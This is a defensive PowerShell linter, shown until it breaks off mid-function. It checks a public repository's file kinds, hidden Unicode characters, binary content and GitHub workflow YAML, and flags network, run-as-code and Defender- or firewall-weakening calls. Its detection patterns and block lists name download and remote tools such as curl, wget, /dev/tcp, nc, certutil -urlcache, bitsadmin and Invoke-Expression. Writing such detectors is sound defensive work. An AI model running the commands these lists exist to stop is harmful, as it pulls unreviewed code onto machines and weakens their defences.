# lint_repo_integrity.ps1 -- nothing gets into this repository, or into the
# machines that build it, except what a reviewer can read.
#
# WHY. This tool is run elevated, by people who may be in danger, on the one
# machine they have. The repository is public. So the ways something hostile
# could arrive without being read are closed here, and kept closed:
#
#   1. FILE KINDS. Every tracked file is one of a short list of text kinds.
#      A program, an archive, a shortcut, an Office file or a script in a
#      language nobody here reads cannot be added without adding its kind to
#      the list below, in a change a reviewer sees.
#   2. CONTENT. No tracked file holds binary content (a NUL byte, or the
#      first bytes of a program or an archive), text that is not valid UTF-8,
#      or a HIDDEN character: the direction marks that make source read one
#      way and run another ("Trojan Source"), zero-width characters, a
#      byte-order mark, tag characters, or a control character. One was
#      already here: CLAUDE.md held a byte-order mark where it meant to show
#      an escape sequence.
#   3. NO LINKS. No symbolic link and no submodule: either one makes the
#      tree hold something that is not in the tree.
#   4. WORKFLOWS. Every action is GitHub's own and pinned to a full commit
#      id (a tag such as @v4 can be moved to other code); the token is
#      read-only; no trigger runs a stranger's pull request with secrets; no
#      expression pastes text a stranger controls into a script; a checkout
#      leaves no credential on disk; and CI installs and downloads nothing.
#      The rule knows ONE way to write uses, permissions and an expression,
#      and fails any other line that names one: YAML has many spellings, and
#      a check that hunts for the bad ones passes the one it never thought
#      of (a review of the first draft found eleven).
#   5. DOORS. A PowerShell file that calls the network, the name service or
#      a way of running text as code must be named below. A new download, a
#      new Invoke-Expression or a Defender setting changed by a shipped tool
#      fails until its file is added to the list on purpose. Read from the
#      syntax tree, so a string a check SEARCHES for is not a call.
#
# What this cannot do: see a call made through a variable (& $x, a type
# named in a string, C# source held in a variable and compiled, an XML
# document told to load an address). It reads the direct forms, so that an
# addition is VISIBLE to a reviewer; it is not a sandbox. The CI download
# rule is a list of known ways to fetch, so a way not on it passes. The two batch files are not
# read for doors here (tools\lint_readonly.ps1 holds their download sites
# behind a gate). Nor can it stop someone who holds the owner's GitHub
# account, or prove a file is harmless: a person still reads it.
# docs/second-machine.md and the USB manifest cover the copy a person
# carries.
#
#   powershell -NoProfile -ExecutionPolicy Bypass -File tools\lint_repo_integrity.ps1 [-SelfTest]
#
# Windows PowerShell 5.1 and pwsh. Pure ASCII. Read-only. Needs git.

[CmdletBinding()]
param(
    [string]$Root = '',
    [switch]$SelfTest
)
$ErrorActionPreference = 'Stop'

# --- The lists. A change here is the review. ---------------------------------

$script:OkExtensions = @('.ps1', '.bat', '.cmd', '.txt', '.md', '.yml', '.json')
$script:OkNames = @('.gitignore', '.gitattributes')
# A .json file is a settings file some tool reads and acts on (an editor's
# tasks, an assistant's hooks, a dev container): each one is named here.
# A batch file is a program nothing here reads for what it reaches (the two
# below have tools\lint_readonly.ps1): each one is named.
$script:OkBatFiles = @('doze_sec.bat', 'doze_sec_noAdmin.bat')
$script:OkJsonFiles = @(
    '.claude/launch.json'            # one preview entry: a local web server over the report folder
)

# The only expressions a workflow may hold. github.ref is refs/pull/N/merge or
# refs/heads/<branch of THIS repository>; it names a concurrency group and is
# never pasted into a script.
$script:OkExpressions = @('github.ref')

# Files that may reach the network. Each asks a fixed HTTPS address, and none
# runs with -readonly.
$script:NetworkFiles = @(
    'tools/self_update_check.ps1',   # the version number of main, to compare
    'tools/threat_list_sync.ps1',    # the indicator lists of main, merged as data
    'tools/vt_check.ps1',            # a file HASH sent to VirusTotal (-vt)
    'tools/vt_ip_check.ps1',         # an IP address sent to VirusTotal (-vt)
    'tools/vt_self_check.ps1'        # this tool's own hashes sent to VirusTotal
)
# Files that may ask the name service, or name this PC through it.
$script:LookupFiles = @(
    'tools/dns_probe.ps1',           # resolves nine well-known names (never with -readonly)
    'tools/log_clear_check.ps1'      # GetHostName only: this PC's own name, no query sent
)
# Files whose compiled (Add-Type) code may name Windows' network libraries.
$script:NetCodeFiles = @(
    'tools/proxy_check.ps1'          # two winhttp.dll calls that READ the stored proxy settings; neither sends anything
)
# Files that may open a socket or listener of their own (a CI plant).
$script:SocketFiles = @(
    '.github/ci/baseline_diff.ps1'   # two loopback listeners the diff must see
)
# Files that may run text as code. All of them run this repository's own text.
$script:RunTextFiles = @(
    'tests/boot_activesetup_ci_mirror.ps1',   # pieces of a CI step, run locally
    '.github/ci/runner_facts.ps1',
    '.github/ci/service_states.ps1',
    'tests/marker_selftest.ps1',
    'tools/lint_threat_list_dates.ps1'
)
# Folders whose scripts may change a Defender setting, add an account, turn a
# firewall profile off or create a BITS transfer job: the plant harness, for a
# throwaway machine only. Nothing under tools\ may.
$script:HarnessFolders = @('tests/', '.github/ci/')

# --- Pure rules ---------------------------------------------------------------

# PURE. '' when a tracked path is one of the kinds this repository holds.
function Get-KindDefect {
    param([string]$Path)
    $name = ([string]$Path -split '/')[-1]
    foreach ($n in $script:OkNames) {
        if ([string]::Equals($name, $n, 'Ordinal')) {
            if (-not [string]::Equals([string]$Path, $n, 'Ordinal')) { return ("'" + $n + "' is kept at the top of the repository only: one in a folder changes how the files beside it are stored or shown, where nobody looks") }
            return ''
        }
    }
    # A .yml is a workflow, read by the workflow rules, or it is not here: an
    # action or a bot's settings file in another folder is read by GitHub and
    # by no rule of this check.
    if ($name.EndsWith('.json', [StringComparison]::Ordinal)) {
        foreach ($j in $script:OkJsonFiles) { if ([string]::Equals([string]$Path, $j, 'Ordinal')) { return '' } }
        return "a '.json' file that is not on the list -- an editor, an assistant or a dev container reads such a file and runs what it says"
    }
    if ($name.EndsWith('.bat', [StringComparison]::Ordinal) -or $name.EndsWith('.cmd', [StringComparison]::Ordinal)) {
        foreach ($j in $script:OkBatFiles) { if ([string]::Equals([string]$Path, $j, 'Ordinal')) { return '' } }
        return "a batch file that is not on the list -- no rule of this check reads what a batch file runs or reaches"
    }
    if ($name.EndsWith('.yml', [StringComparison]::Ordinal) -and ([string]$Path -cnotmatch '\A\.github/workflows/[A-Za-z0-9_\-]+\.yml\z')) { return "a '.yml' file outside .github/workflows/ -- GitHub reads some of those (an action, a bot's settings) and this check reads none" }
    $dot = $name.LastIndexOf('.')
    $ext = if ($dot -gt 0) { $name.Substring($dot) } else { '' }
    foreach ($e in $script:OkExtensions) { if ([string]::Equals($ext, $e, 'Ordinal')) { return '' } }
    if ($ext -eq '') { return 'a file with no extension is not one of the kinds this repository holds' }
    return ("a '" + $ext + "' file is not one of the kinds this repository holds (" + ($script:OkExtensions -join ' ') + ')')
}

# PURE. '' for an ordinary file. Git's mode says link (120000) or submodule
# (160000) before any content is read.
function Get-ModeDefect {
    param([string]$Mode)
    if ($Mode -eq '120000') { return 'a symbolic link: the tree would hold something that is not in the tree' }
    if ($Mode -eq '160000') { return 'a submodule: code from another repository, pinned by nothing a reviewer reads here' }
    if ($Mode -ne '100644' -and $Mode -ne '100755') { return ('git mode ' + $Mode + ' is not an ordinary file') }
    return ''
}

$script:Magics = @(
    @{ Name = 'a Windows program (MZ)';        Bytes = [byte[]](0x4D, 0x5A) },
    @{ Name = 'a ZIP archive or Office file';  Bytes = [byte[]](0x50, 0x4B, 0x03, 0x04) },
    @{ Name = 'a Linux program (ELF)';         Bytes = [byte[]](0x7F, 0x45, 0x4C, 0x46) },
    @{ Name = 'a 7z archive';                  Bytes = [byte[]](0x37, 0x7A, 0xBC, 0xAF) },
    @{ Name = 'a RAR archive';                 Bytes = [byte[]](0x52, 0x61, 0x72, 0x21) },
    @{ Name = 'a gzip archive';                Bytes = [byte[]](0x1F, 0x8B) },
    @{ Name = 'a cabinet file';                Bytes = [byte[]](0x4D, 0x53, 0x43, 0x46) },
    @{ Name = 'a PDF';                         Bytes = [byte[]](0x25, 0x50, 0x44, 0x46) },
    @{ Name = 'an OLE file (old Office, MSI)'; Bytes = [byte[]](0xD0, 0xCF, 0x11, 0xE0) }
)

# Hidden characters, by code point. Written as .NET regex escapes, so this
# file stays ASCII and holds none of them itself.
# Direction marks, zero-width and invisible characters, every space that is
# not the ordinary one (a no-break space in a command is not a separator),
# filler letters that show as nothing, variation selectors and tag characters
# (both can carry hidden text), interlinear marks.
$script:HiddenRx = New-Object System.Text.RegularExpressions.Regex('[\u202A-\u202E\u2066-\u2069\u200B-\u200F\u2060-\u2064\u206A-\u206F\u061C\uFEFF\u00AD\u180E\u2028\u2029\u00A0\u1680\u2000-\u200A\u202F\u205F\u3000\u034F\u115F\u1160\u3164\uFFA0\uFE00-\uFE0F\uFFF9-\uFFFB]|\uDB40[\uDC00-\uDDEF]')
$script:ControlRx = New-Object System.Text.RegularExpressions.Regex('[\x00-\x08\x0B\x0C\x0E-\x1F\x7F-\x9F]')

# PURE. What is wrong with a file's bytes; nothing for ordinary text.
function Get-ContentDefects {
    param([byte[]]$Bytes)
    $out = New-Object System.Collections.Generic.List[string]
    if ($null -eq $Bytes -or $Bytes.Length -eq 0) { return @($out) }
    foreach ($m in $script:Magics) {
        $mb = [byte[]]$m.Bytes
        if ($Bytes.Length -ge $mb.Length) {
            $same = $true
            for ($i = 0; $i -lt $mb.Length; $i++) { if ($Bytes[$i] -ne $mb[$i]) { $same = $false; break } }
            if ($same) { $out.Add('starts with the first bytes of ' + $m.Name); break }
        }
    }
    if ([Array]::IndexOf($Bytes, [byte]0) -ge 0) { $out.Add('holds a NUL byte: binary content, not text'); return @($out) }
    $text = $null
    try { $text = (New-Object System.Text.UTF8Encoding($false, $true)).GetString($Bytes) }
    catch { $out.Add('is not valid UTF-8 text'); return @($out) }
    # A carriage return with no line feed after it: one line to a reader and
    # to this check, two to YAML and to some tools (a comment that hides the
    # line after it).
    for ($i = 0; $i -lt $text.Length; $i++) {
        if ($text[$i] -eq [char]13 -and ($i + 1 -ge $text.Length -or $text[$i + 1] -ne [char]10)) {
            $line = 1; for ($k = 0; $k -lt $i; $k++) { if ($text[$k] -eq [char]10) { $line++ } }
            $out.Add('a carriage return with no line feed after it (first at line ' + $line + '): some tools read one line there and some read two')
            break
        }
    }
    foreach ($rx in $script:HiddenRx, $script:ControlRx) {
        $seen = @{}
        foreach ($m in $rx.Matches($text)) {
            $cp = if ($m.Value.Length -eq 2) { [char]::ConvertToUtf32($m.Value, 0) } else { [int][char]$m.Value }
            $key = '{0:X4}' -f $cp
            if ($seen.ContainsKey($key)) { continue }
            $seen[$key] = $true
            $line = 1; for ($i = 0; $i -lt $m.Index; $i++) { if ($text[$i] -eq [char]10) { $line++ } }
            $what = if ($rx -eq $script:HiddenRx) { 'a hidden character' } else { 'a control character' }
            $out.Add($what + ' U+' + $key + ' (first at line ' + $line + '): it changes what the text means without showing')
        }
    }
    return @($out)
}

# PURE. '' for a .gitattributes line this repository has a use for: a
# comment, or a pattern with '-text' (store the file's line endings as they
# are). Any other attribute changes what git does with a file -- a filter
# runs a program on it, 'linguist-generated' folds its changes away in a
# review, 'export-ignore' leaves it out of the ZIP -- and is refused.
function Get-AttributeDefect {
    param([string]$Line)
    $l = ([string]$Line).TrimEnd(' ', "`t", "`r")
    if ($l -cmatch '\A\s*(#.*)?\z') { return '' }
    if ($l -cmatch '\A[A-Za-z0-9_.*/\-]+ +-text\z') { return '' }
    return ("'" + $l + "' sets an attribute other than -text: it would change how git stores, shows or exports a file")
}

# PURE. What is wrong with a workflow file's text.
#
# A workflow is YAML, and YAML has many ways to write one thing: a quoted key,
# a key with an escape in it ("u\x73es"), a {flow: map}, a '? key', an anchor,
# a value on the next line. Two drafts of this rule hunted for the bad shapes
# and two reviews wrote one it had not thought of, each time. So this does
# not hunt. Every line outside a script body must be ONE of:
#     a comment or a blank line
#     key:            key: value          - key: value
#     - item          (a branch or a path filter)
# with the key a plain word on the list below, and the value free of what
# YAML acts on. A script body is the block under 'run: |'. Anything else is a
# defect: a line this check cannot read is never a pass. On top of that:
#   on           only push, pull_request, workflow_dispatch
#   uses         only  uses: <an action on the list>@<40 hex>[ # note]
#   permissions  only the two top-level lines  permissions: / contents: read
#   ${{ }}       only  ${{ github.ref }}  on a  group:  line
#   checkout     persist-credentials: false, directly under its with:
# The expression and download checks read every line, script bodies and
# comments included: GitHub fills in an expression wherever it stands, and
# cmd does not know '#' as a comment.
$script:OkActions = @('actions/checkout', 'actions/upload-artifact')
$script:OkTriggers = @('push', 'pull_request', 'workflow_dispatch')
$script:OkKeys = @('name', 'on', 'push', 'pull_request', 'workflow_dispatch', 'branches', 'paths', 'permissions', 'contents', 'concurrency', 'group', 'cancel-in-progress',
    'jobs', 'runs-on', 'timeout-minutes', 'steps', 'uses', 'with', 'persist-credentials', 'fetch-depth', 'run', 'shell', 'if', 'path', 'if-no-files-found', 'retention-days')
$script:OkPlaces = @{
    'on|4'          = @('branches', 'paths')
    'permissions|2' = @('contents')
    'concurrency|2' = @('group', 'cancel-in-progress')
    'jobs|4'        = @('name', 'runs-on', 'steps', 'timeout-minutes')
    'jobs|8'        = @('name', 'uses', 'with', 'run', 'shell', 'if', 'timeout-minutes')
    'jobs|10'       = @('name', 'fetch-depth', 'persist-credentials', 'path', 'if-no-files-found', 'retention-days')
}
$script:OkShells = @('bash', 'cmd', 'powershell', 'pwsh')
$script:OkIf = @('always()', 'failure()', 'success()')
function Test-InList { param([string]$x, [string[]]$List) foreach ($e in $List) { if ([string]::Equals($x, $e, 'Ordinal')) { return $true } } return $false }
function Get-WorkflowDefects {
    param([string]$Text)
    $out = New-Object System.Collections.Generic.List[string]
    $lines = @(([string]$Text) -split "`r?`n")
    $permAt = New-Object System.Collections.Generic.List[int]
    $bodyCol = -1
    $top = ''
    $listOk = $false
    for ($i = 0; $i -lt $lines.Count; $i++) {
        $l = [string]$lines[$i]
        $n = $i + 1

        # --- every line ---
        $opens = [regex]::Matches($l, '\$\{\{').Count
        if ($opens -gt 0) {
            $okCount = 0
            foreach ($m in [regex]::Matches($l, '\$\{\{ ([A-Za-z0-9_.]+) \}\}')) { if (Test-InList ([string]$m.Groups[1].Value) $script:OkExpressions) { $okCount++ } }
            if ($okCount -ne $opens) { $out.Add("line ${n}: an expression that is not on the list (" + (($script:OkExpressions | ForEach-Object { '${{ ' + $_ + ' }}' }) -join ', ') + ') or is not written whole on one line -- an expression is pasted into the script before it runs, so one a stranger controls (a branch name, a pull request title) is a command') }
            elseif ($l -cnotmatch '\A +group: ') { $out.Add("line ${n}: an expression outside a concurrency group: line -- it is pasted into whatever holds it before that runs") }
        }
        $fetch = Get-FetchDefect $l
        if ($fetch) { $out.Add("line ${n}: " + $fetch) }
        if ($l -cmatch 'GITHUB_HEAD_REF') { $out.Add("line ${n}: GITHUB_HEAD_REF is the branch name a stranger chose for a pull request -- in a script it is their text") }

        # --- a script body is text, not structure ---
        if ($bodyCol -ge 0) {
            $ind = ($l -replace '\A( *).*', '$1').Length
            if ($l -cmatch '\A\s*\z' -or $ind -gt $bodyCol) { continue }
            $bodyCol = -1
        }
        if ($l -cmatch '\A *(#.*)?\z') { continue }

        # --- structure: one of the shapes, or a defect ---
        $km = [regex]::Match($l, '\A( *)(- )?([A-Za-z0-9_\-]+):(?: (.*))?\z')
        if (-not $km.Success) {
            if ($l -cmatch '\A +- (''[A-Za-z0-9_.*/\-]+''|"[A-Za-z0-9_.*/\-]+"|[A-Za-z0-9_.*/\-]+)\z') {
                # 'on:' may be written as a list too, and a list item is
                # read by no rule below: allowed under branches: and paths:.
                if (-not $listOk) { $out.Add("line ${n}: a list item is allowed under 'branches:' and 'paths:' only -- anywhere else (the triggers under 'on:' above all) it names something no rule here reads") }
            } else {
                $out.Add("line ${n}: not a line this check can read -- outside a script body a line is 'key: value' with a plain key, a plain list item, or a comment. A quoted or escaped key, a flow map, an anchor, a tab or a value carried onto the next line is refused, because each can spell something this check then does not see")
            }
            continue
        }
        $col = $km.Groups[1].Value.Length + $km.Groups[2].Value.Length
        $key = [string]$km.Groups[3].Value
        $hasVal = $km.Groups[4].Success
        $val = if ($hasVal) { [string]$km.Groups[4].Value } else { '' }
        $listOk = ((-not $hasVal) -and (-not $km.Groups[2].Success) -and ($key -ceq 'branches' -or $key -ceq 'paths'))
        if ($top -ceq 'on' -and $km.Groups[2].Success) { $out.Add("line ${n}: under 'on:' nothing is written as a list item -- a trigger is a key on its own line"); continue }
        if ($col -eq 0) {
            $top = $key
            # 'run: |' at the left margin would make every line after it a
            # script body to this check, and so unread.
            if (-not (Test-InList $key @('name', 'on', 'permissions', 'concurrency', 'jobs'))) { $out.Add("line ${n}: '" + $key + "' is not one of the keys a workflow has at its left margin (name, on, permissions, concurrency, jobs)"); continue }
        }
        $isJobId = ($top -ceq 'jobs' -and $col -eq 2 -and -not $km.Groups[2].Success)
        if ($isJobId) {
            if ($hasVal) { $out.Add("line ${n}: a job is written as its name and a block under it, nothing on the same line") }
            continue
        }
        if ($top -ceq 'on' -and $col -eq 2 -and -not (Test-InList $key $script:OkTriggers)) { $out.Add("line ${n}: the trigger '" + $key + "' is not on the list (" + ($script:OkTriggers -join ', ') + ') -- some triggers run with this repository''s token and secrets on text a stranger wrote'); continue }
        if (-not (Test-InList $key $script:OkKeys)) {
            $out.Add("line ${n}: the key '" + $key + "' is not on the list of keys these workflows use (a container, a service, an environment, secrets, a matrix and the rest are each a way to bring in code or text nobody reads here): add it to the list in tools\lint_repo_integrity.ps1 on purpose")
            continue
        }
        # A key has its place. Three reviews each hid the rest of a file
        # behind a 'run: |' the check took for a script body at a column no
        # step is written at, reached through a different value each time.
        # So the place is checked, not the value that led there: under each
        # top-level key, a key is allowed at the columns below and no other.
        $place = $top + '|' + $col
        # (permissions and contents have their own rule below: one place,
        # one form.)
        $here = @()
        if ($script:OkPlaces.ContainsKey($place)) { $here = @($script:OkPlaces[$place]) }
        if ($col -gt 0 -and -not ($top -ceq 'on' -and $col -eq 2) -and $key -cne 'permissions' -and $key -cne 'contents' -and -not (Test-InList $key $here)) {
            $out.Add("line ${n}: '" + $key + "' under '" + $top + "' at column " + $col + ' is not a place that key has in these workflows (two spaces a level: a job''s keys at 4, a step''s at 8, an action''s inputs at 10) -- a key somewhere else is read by YAML as part of something this check does not see')
            continue
        }
        if ($key -ceq 'on' -and $hasVal) { $out.Add("line ${n}: the triggers are listed one per line under 'on:', so each can be read") }

        # A value starts with a character on a short list. 'key:  x' (two
        # spaces) put a space first, and every test below that is anchored
        # at the start then looked at the space: an open quote, a flow map
        # and an anchor each passed that way.
        if ($hasVal -and $val -cnotmatch '\A([A-Za-z0-9''"|>$._/(\[]|\z)') {
            $out.Add("line ${n}: the value of '" + $key + "' starts with a character no value here starts with (a second space, a flow map, an anchor, a tag) -- written so, YAML reads it one way and this check another")
        }
        if ($hasVal) {
            if ($val -cmatch '\A[|>]') {
                if ($key -cne 'run' -or $val -cnotmatch '\A[|>][+\-]?\z') { $out.Add("line ${n}: a text block is allowed under 'run:' only, written '|' or '>' with nothing after it") }
                else { $bodyCol = $col }
            }
            elseif ($val -cmatch '\A[{&*!%@`]' -or $val -cmatch '\\\z' -or ($val -cmatch '\A"' -and $val.Contains('\')) -or ($val -cmatch '\A\[' -and ($key -cne 'branches' -or $val -cnotmatch '\A\[[A-Za-z0-9_][A-Za-z0-9_.*/\-]*(, [A-Za-z0-9_][A-Za-z0-9_.*/\-]*)*\]( +#.*)?\z')) -or $val.Contains("`t")) {
                $out.Add("line ${n}: the value of '" + $key + "' starts or ends with something YAML acts on (a flow map, an anchor, a tag, an escape inside double quotes, a line carried on with a backslash; a list in brackets is allowed for branches: only, closed on its line and holding plain names)")
            }
            # A quote left open carries the value onto the next lines: YAML
            # then reads as ONE name what this check reads as lines, and a
            # 'run: |' among them hides the rest of the file from it.
            elseif (($val -cmatch "\A'" -and $val -cnotmatch "\A'[^']*'( +#.*)?\z") -or ($val -cmatch '\A"' -and $val -cnotmatch '\A"[^"]*"( +#.*)?\z')) {
                $out.Add("line ${n}: the value of '" + $key + "' opens a quote and does not close it on the same line (or holds a second quote) -- a value carried onto the next line is read differently by YAML and by this check")
            }
        }
        if ($key -ceq 'shell' -and -not (Test-InList $val $script:OkShells)) { $out.Add("line ${n}: shell '" + $val + "' is not one of " + ($script:OkShells -join ', ') + ' -- a shell line can be any command') }
        if ($key -ceq 'if' -and -not (Test-InList $val $script:OkIf)) { $out.Add("line ${n}: 'if: " + $val + "' -- GitHub reads an if: as an expression even with no braces; only " + ($script:OkIf -join ', ') + ' are used here') }
        if ($key -ceq 'runs-on' -and $val -cnotmatch '\A((ubuntu|windows)-[a-z0-9.]+|windows-11-arm)\z') { $out.Add("line ${n}: runs-on '" + $val + "' is not one of GitHub's own ubuntu or windows runners") }

        if ($key -ceq 'permissions') {
            $next = if ($i + 1 -lt $lines.Count) { [string]$lines[$i + 1] } else { '' }
            $after = ''
            for ($j = $i + 2; $j -lt $lines.Count; $j++) { if ($lines[$j] -cnotmatch '\A\s*(#.*)?\z') { $after = [string]$lines[$j]; break } }
            if ($l -cne 'permissions:' -or $next -cne '  contents: read' -or $after -cmatch '\A\s') {
                $out.Add("line ${n}: permissions is allowed in one form only -- 'permissions:' at the top level with the one line '  contents: read' under it. No job here pushes, comments or releases, so none gets more")
            } else { $permAt.Add($n) }
        }
        if ($key -ceq 'contents' -and ($i -eq 0 -or [string]$lines[$i - 1] -cne 'permissions:')) { $out.Add("line ${n}: 'contents:' belongs directly under the top-level 'permissions:' and nowhere else") }

        if ($key -ceq 'uses') {
            $um = [regex]::Match($val, '\A([a-z0-9\-]+)/([a-z0-9\-]+)@([0-9a-f]{40})( +#.*)?\z')
            if (-not $um.Success) {
                $out.Add("line ${n}: 'uses' is allowed in one form only -- uses: <owner>/<name>@<the full 40-character commit id>. A tag or a branch can be moved to other code; a local action, a reusable workflow or a container image is not read by this check")
                continue
            }
            $act = [string]$um.Groups[1].Value + '/' + [string]$um.Groups[2].Value
            if (-not (Test-InList $act $script:OkActions)) { $out.Add("line ${n}: the action '" + $act + "' is not on the list (" + ($script:OkActions -join ', ') + ') -- each action is code that runs with the job''s token') }
            if ($act -ceq 'actions/checkout') {
                # persist-credentials: false must be a DIRECT child of this
                # step's own with:.
                # Counted, not found: of two with: blocks, or two
                # persist-credentials lines, YAML keeps the last.
                $kept = $false; $inWith = $false; $childInd = -1; $withs = 0; $pcs = 0
                for ($j = $i + 1; $j -lt $lines.Count; $j++) {
                    $t = [string]$lines[$j]
                    if ($t -cmatch '\A\s*(#.*)?\z') { continue }
                    $tInd = ($t -replace '\A( *).*', '$1').Length
                    if ($tInd -lt $col) { break }
                    if ($tInd -eq $col) { $inWith = ($t -cmatch '\A *with:\z'); if ($inWith) { $withs++ }; $childInd = -1; continue }
                    if (-not $inWith) { continue }
                    if ($childInd -lt 0) { $childInd = $tInd }
                    if ($t -cmatch 'persist-credentials') { $pcs++ }
                    if ($tInd -eq $childInd -and $t -cmatch '\A *persist-credentials: false( +#.*)?\z') { $kept = $true }
                }
                if ($withs -gt 1 -or $pcs -gt 1) { $kept = $false }
                if (-not $kept) { $out.Add("line ${n}: this checkout leaves the job's token in .git/config -- set persist-credentials: false directly under its with:") }
            }
        }
    }
    if ($permAt.Count -eq 0) { $out.Add("no top-level 'permissions:' / '  contents: read' -- the token then gets whatever the repository default is") }
    if ($permAt.Count -gt 1) { $out.Add('permissions is written ' + $permAt.Count + ' times (lines ' + ($permAt -join ', ') + '): once, at the top level') }
    return @($out)
}

# PURE. '' unless a line of CI installs or downloads something. CI runs on
# what the runner image holds and what this repository holds, nothing else.
function Get-FetchDefect {
    param([string]$Line)
    $l = [string]$Line
    # An option may stand between the program and its verb (apt-get -y
    # install, pip -q install, git -c a=b clone).
    $opt = '(\s+-\S+(\s+("[^"]*"|''''[^'''']*''''|[^\s-]\S*))?)*\s+'
    $rx = '(?i)(\bnpm' + $opt + '(i|install|ci)\b|\bnpx\s|\bpipx?[0-9.]*' + $opt + '(install|download)\b|\bchoco' + $opt + 'install\b|\bwinget' + $opt + 'install\b|\bscoop' + $opt + 'install\b|\bInstall-(Module|Package|Script)\b|\bSave-Module\b|\bapt(-get)?' + $opt + 'install\b|\bgo' + $opt + 'install\b|\bcargo' + $opt + 'install\b|\bdotnet\s+tool\b|\bgem' + $opt + 'install\b|\bbrew' + $opt + 'install\b|\bcurl(\.exe)?["'']?(\s|\\?\z)|\bwget(\.exe)?["'']?(\s|\\?\z)|\bgit' + $opt + '(clone|fetch|pull|submodule|remote)\b|\bdocker' + $opt + '(run|pull|build|exec|compose|load)\b|\bgh' + $opt + '(release|api|repo|run|workflow|extension)\b|/dev/tcp/|\burllib\b|\brequests\.(get|post)\b|\bnc\s+-|\bInvoke-WebRequest\b|\bInvoke-RestMethod\b|\biwr\s|\birm\s|\bStart-BitsTransfer\b|\bNet\.WebClient\b|\bNet\.Http\b|\bDownload(String|File|Data)\b|\bbitsadmin\s+/transfer\b|\bcertutil\b.*-urlcache|\bGITHUB_EVENT_PATH\b)'
    $m = [regex]::Match($l, $rx)
    if ($m.Success) { return ("CI installs or downloads something ('" + $m.Value.Trim() + "'): it runs on what the runner image and this repository hold, nothing else") }
    return ''
}

# PURE given a syntax tree. The doors a PowerShell file uses: 'network',
# 'socket', 'runtext', 'weaken'. Read from the tree, so a word inside a string
# or a comment is not a call.
function Get-ScriptDoors {
    param($Ast)
    $doors = New-Object System.Collections.Generic.List[string]
    # Names are compared lower-cased by ToLowerInvariant and then by
    # character code: a language rule (Turkish i) must not hide one.
    function InList { param([string]$x, [string[]]$List) foreach ($e in $List) { if ([string]::Equals($x, $e, 'Ordinal')) { return $true } } return $false }
    $netCmd = @('new-webserviceproxy', 'send-mailmessage', 'invoke-webrequest', 'iwr', 'invoke-restmethod', 'irm', 'start-bitstransfer', 'curl', 'curl.exe', 'wget', 'wget.exe', 'ftp', 'ftp.exe', 'tftp', 'tftp.exe', 'mshta', 'mshta.exe', 'ssh', 'ssh.exe', 'scp', 'scp.exe')
    $lookCmd = @('resolve-dnsname', 'test-netconnection', 'tnc', 'test-connection', 'nslookup', 'nslookup.exe', 'ping', 'ping.exe')
    $runCmd = @('invoke-expression', 'iex')
    $weakCmd = @('set-mppreference', 'add-mppreference', 'new-localuser', 'add-localgroupmember', 'set-netfirewallprofile', 'disable-netfirewallrule', 'set-executionpolicy', 'install-module', 'install-package', 'install-script', 'save-module', 'bitsadmin', 'bitsadmin.exe')
    $shells = @('powershell', 'powershell.exe', 'pwsh', 'pwsh.exe')
    # Types that only hold an address or describe this PC's own adapters.
    $netType = '\A(system\.)?net\.(?!ipaddress\z|ipendpoint\z|networkinformation\.(?!ping)|sockets\.|dns\z)'
    $sockType = '\A(system\.)?net\.sockets\.(?!addressfamily\z|sockettype\z|protocoltype\z)'
    # What compiled code names when it reaches the network.
    $netWords = '(system\.net\b|net\.webclient|net\.http|webclient|httpclient|urldownloadtofile|urlmon|wininet|winhttp|ws2_32|internetopen|\bsocket\b|tcpclient|xmlhttp|internetexplorer\.application)'
    # Programs that fetch, named among the arguments of another program.
    $netProgs = '(\bcurl(\.exe)?\b|\bwget(\.exe)?\b|\bcertutil(\.exe)?\b.*(urlcache|verifyctl)|\bbitsadmin(\.exe)?\b|\bmshta(\.exe)?\b|\btftp(\.exe)?\b|\bftp(\.exe)?\s+-|\bssh(\.exe)?\s|\bscp(\.exe)?\s)'
    foreach ($c in $Ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true)) {
        $name = [string]$c.GetCommandName()
        # By its last part: C:\Windows\System32\curl.exe is curl.exe.
        $low = (($name -split '[\\/]')[-1]).ToLowerInvariant()
        $ln = $c.Extent.StartLineNumber
        $all = ([string]$c.Extent.Text).ToLowerInvariant()
        if (InList $low $netCmd) { $doors.Add('network|' + $name + '|' + $ln) }
        if (InList $low $lookCmd) { $doors.Add('lookup|' + $name + '|' + $ln) }
        if (InList $low $runCmd) { $doors.Add('runtext|' + $name + '|' + $ln) }
        if (InList $low $weakCmd) { $doors.Add('weaken|' + $name + '|' + $ln) }
        # A stock program told to change an account, the firewall or a
        # Defender policy value; and one told to fetch from an address.
        if ((InList $low @('net', 'net.exe', 'net1', 'net1.exe')) -and $all -cmatch '\s(users?|localgroup|accounts)\b.*\s/[a-z]') { $doors.Add('weaken|' + $name + ' (changes an account, a group or the password rules)|' + $ln) }
        if ((InList $low @('start-process', 'saps', 'start', 'cmd', 'cmd.exe')) -and $all -cmatch '\bnet1?(\.exe)?\s+(users?|localgroup|accounts)\b.*\s/[a-z]') { $doors.Add('weaken|' + $name + ' (net, changing an account)|' + $ln) }
        if ((InList $low @('netsh', 'netsh.exe')) -and $all -cmatch '\s(set|add|delete|reset|import|exec|-f)(\s|\z)') { $doors.Add('weaken|' + $name + ' (changes a network or firewall setting)|' + $ln) }
        if ((InList $low @('reg', 'reg.exe')) -and $all -cmatch '\A\S+\s+import\s') { $doors.Add('weaken|' + $name + ' import (writes whatever the file holds)|' + $ln) }
        if ((InList $low @('reg', 'reg.exe', 'set-itemproperty', 'sp', 'new-itemproperty', 'remove-itemproperty', 'rp', 'new-item', 'ni', 'remove-item', 'ri', 'del', 'rm')) -and $all -cmatch 'windows defender|windowsfirewall|firewallpolicy' -and $all -cnotmatch '\A\S+\s+query\s') { $doors.Add('weaken|' + $name + ' (writes under a Defender or firewall policy key)|' + $ln) }
        if ((InList $low @('msiexec', 'msiexec.exe', 'regsvr32', 'regsvr32.exe', 'rundll32', 'rundll32.exe')) -and $all -cmatch 'https?:|\\\\|/i\S*\s+["'']?\$') { $doors.Add('network|' + $name + ' (an address, or a source worked out at run time, among its arguments)|' + $ln) }
        if (InList $low @('enter-pssession', 'etsn', 'new-pssession', 'nsn', 'new-cimsession')) { $doors.Add('network|' + $name + ' (a session on another computer)|' + $ln) }
        if ((InList $low @('invoke-command', 'icm', 'get-wmiobject', 'gwmi', 'get-ciminstance', 'gcim', 'invoke-wmimethod', 'invoke-cimmethod')) -and $all -cmatch '\s-(cn|com[a-z]*|connectionuri|hostname|cimsession)\b') { $doors.Add('network|' + $name + ' (on another computer)|' + $ln) }
